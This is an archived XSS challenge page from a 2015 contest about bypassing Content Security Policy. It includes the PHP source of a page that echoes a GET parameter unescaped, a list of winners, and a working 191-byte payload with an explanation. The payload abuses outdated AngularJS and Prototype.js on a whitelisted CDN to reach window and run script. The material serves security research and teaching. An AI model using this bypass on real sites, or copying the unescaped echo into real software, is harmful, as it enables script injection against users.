URL
====

https://html5sec.org/minichallenges/3

Rules
====

Welcome to yet another XSS challenge. This time, you, the fellow contestant, are confronted with a powerful adversary: The Content Security Policy.

CSP is cool. Even if the websites in scope are injectable, an attacker cannot do no nothing no more. Perfect. Let's throw escaping, encoding and filtering overboard because the magic headers will protect us! Yay :D

But is CSP really that powerful? Will it really be the end of XSS - or is there a way around in many situations just like this one?

Let's see. Your goal is to inject payload that causes an alert(1337) to fire. 

1. Execute alert(1337) via GET parameter xss on this domain
1. Only modern browsers that support CSP are accepted (FF38+, Chrome 43+, Edge)
1. Please don't try to find a file that echoes "alert(1337)" on this domain. Even if you find one, it would not be a valid solution.
1. There is at least one model solution.
1. Minimal user interaction is permitted
1. In the end, the shortest vector will win.

Sources
====

```html
<?php
header('Content-Security-Policy: default-src \'self\' ajax.googleapis.com');
header('Content-Type: text/html; charset=utf-8');
header('X-Frame-Options: deny');
header('X-Content-Type-Options: nosniff');
?><!doctype html>
<html>
<head>
<title>Sh*t, it's CSP!</title>
<script src="https://ajax.googleapis.com/ajax/libs/jquery/2.1.3/jquery.min.js"></script>
</head>
<body class="<?php echo $_GET['xss']; ?>">
     <h1>CSP ruined my Pentest-Report!</h1>
     <h3>Wait, yours too? Let's do something about it :)</h3>
     <hr />
     <p>
     	Welcome to yet another XSS challenge. This time, you, the fellow contestant, are confronted with a powerful adversary: The <b>C</b>ontent <b>S</b>ecurity <b>P</b>olicy. 
     	<br /><br />
     	CSP is cool. Even if the websites in scope are injectable, an attacker cannot do no nothing no more. Perfect. 
     	Let's throw escaping, encoding and filtering overboard because the magic headers will protect us! Yay :D
     	<br /><br />
     	But is CSP really that powerful? Will it really be the end of XSS - or is there a way around in many situations just like this one?
     	<br /><br />
     	Let's see. Your goal is to inject payload that causes an <code>alert(1337)</code> to fire.
     </p>
     <h3>The Rules</h3>
     <ol>
     	<li>Execute <code>alert(1337)</code> via GET parameter <code>xss</code> on this domain</li>
     	<li>Only modern browsers that support CSP are accepted (FF38+, Chrome 43+, Edge)</li>
        <li>Please don't try to find a file that echoes "alert(1337)" on this domain. Even if you find one, it would not be a valid solution.
     	<li>There is at least one model solution.</li>
        <li>Minimal user interaction is permitted</li>
     	<li>In the end, the shortest vector will win.</li>
     </ol>
     <h3>The Winners</h3>
     <ol>
        <li>@mage_1868 with unexpected but fully valid 107 bytes! Wow! (9th of July 2015)</li>
        <li>@stamparm with another 107 characters (9th of July 2015)</li>
        <li>@kinugawamasato, now also with 107 bytes (9th of July 2015)</li>
        <li>@en4rab with another 107 bytes (10th of July 2015)</li>
        <li>@garethheyes from the Scottish Highlands with 107 bytes (11th of July 2015)</li>
        <li>@cbothamy with only but 115 bytes of payload (10th of July 2015)</li>
        <li>@vokiel with another 115 bytes (13th of July 2015)</li>
        <li>@filedescriptor with sensational 127 bytes (9th of July 2015)</li>
        <li>@freddyb with no more than 127 bytes of glory (9th of July 2015)</li>
        <li>@benhayak with another 127 bytes (10th of July 2015)</li>
        <li>@cgvwzq with 127 bytes (10th of July 2015)</li>
        <li>@iwasakinoriaki with 127 bytes (10th of July 2015)</li>
        <li>@tyage with competitive 128 bytes (9th of July 2015)</li>
        <li>@slekies with another 128 bytes (9th of July 2015)</li>
        <li>@fransrosen with 128 bytes (9th of July 2015)</li>
        <li>@securitymb with 128 bytes (9th of July 2015)</li>
        <li>@bmantra and Alenvers with 128 bytes (10th of July 2015)</li>
        <li>InfernalQuack with elegant 129 bytes (11th of July 2015)</li>
        <li>@kuza55 with 132 bytes (9th of July 2015)</li>
        <li>@p_wiaderny with another 132 bytes (11th of July 2015)</li>
        <li>@tehjh with a very unorthodox approach using 191 bytes (9th of July 2015)</li>
        <li>@avlidienbrunn with very unconventional, user-interaction-free 217 bytes (9th of July 2015)</li>
     	<li>You?</li>
     </ol>
     <p>
     	You solved it? Send an email to <a href="mailto:mario@cure53.de?subject=I defeated CSP!">mario@cure53.de</a>.
     </p>
</body>
<!--
<?php readfile(__FILE__); ?>
```

Winners
====

1. @mage_1868 with unexpected but fully valid 107 bytes! Wow! (9th of July 2015)
1. @stamparm with another 107 characters (9th of July 2015)
1. @kinugawamasato, now also with 107 bytes (9th of July 2015)
1. @en4rab with another 107 bytes (10th of July 2015)
1. @garethheyes from the Scottish Highlands with 107 bytes (11th of July 2015)
1. @cbothamy with only but 115 bytes of payload (10th of July 2015)
1. @vokiel with another 115 bytes (13th of July 2015)
1. @filedescriptor with sensational 127 bytes (9th of July 2015)
1. @freddyb with no more than 127 bytes of glory (9th of July 2015)
1. @benhayak with another 127 bytes (10th of July 2015)
1. @cgvwzq with 127 bytes (10th of July 2015)
1. @iwasakinoriaki with 127 bytes (10th of July 2015)
1. @tyage with competitive 128 bytes (9th of July 2015)
1. @slekies with another 128 bytes (9th of July 2015)
1. @fransrosen with 128 bytes (9th of July 2015)
1. @securitymb with 128 bytes (9th of July 2015)
1. @bmantra and Alenvers with 128 bytes (10th of July 2015)
1. InfernalQuack with elegant 129 bytes (11th of July 2015)
1. @kuza55 with 132 bytes (9th of July 2015)
1. @p_wiaderny with another 132 bytes (11th of July 2015)
1. @tehjh with a very unorthodox approach using 191 bytes (9th of July 2015)
1. @avlidienbrunn with very unconventional, user-interaction-free 217 bytes (9th of July 2015)

Submissions
====

Shown below are the most interesting submissions. Many submissions were almost 100% identical, yet some were clearly sticking out and used remarkable techniques.

Our model solution used a trick to bypass CSP: The Google-CDN, white-listed by the CSP rules on this page, offers outdated versions of AngularJS. Those outdated versions allow for a CSP bypass based on AngularJS' CSP-mode.

**TBD**

107 Bytes
=====
```html
```

127 Bytes
=====
```html
```

191 Bytes
=====
```html
"ng-app ng-csp><base href=//ajax.googleapis.com/ajax/libs/><script src=angularjs/1.0.1/angular.js></script><script src=prototype/1.7.2.0/prototype.js></script>{{$on.curry.call().alert(1337
```
This submission is very interesting as it abuses an effect from combining Prototype.js with AngularJS. AngularJS quite successfully prohibits access to `window` using its integrated sandbox. Yet, Prototype.JS extends functions with the `curry` property, that upon being called with `call()` returns a `window` object - without AngularJS noticing. This means, we can use Prototype.JS to get hands on `window` and execute almost arbitrary methods of that object.

The white-listed Google-CDN provides both outdated AngularJS versions as well as Prototype.JS - giving us access to what we need to operate on `window` as we like it.   


217 Bytes
=====
```html
```
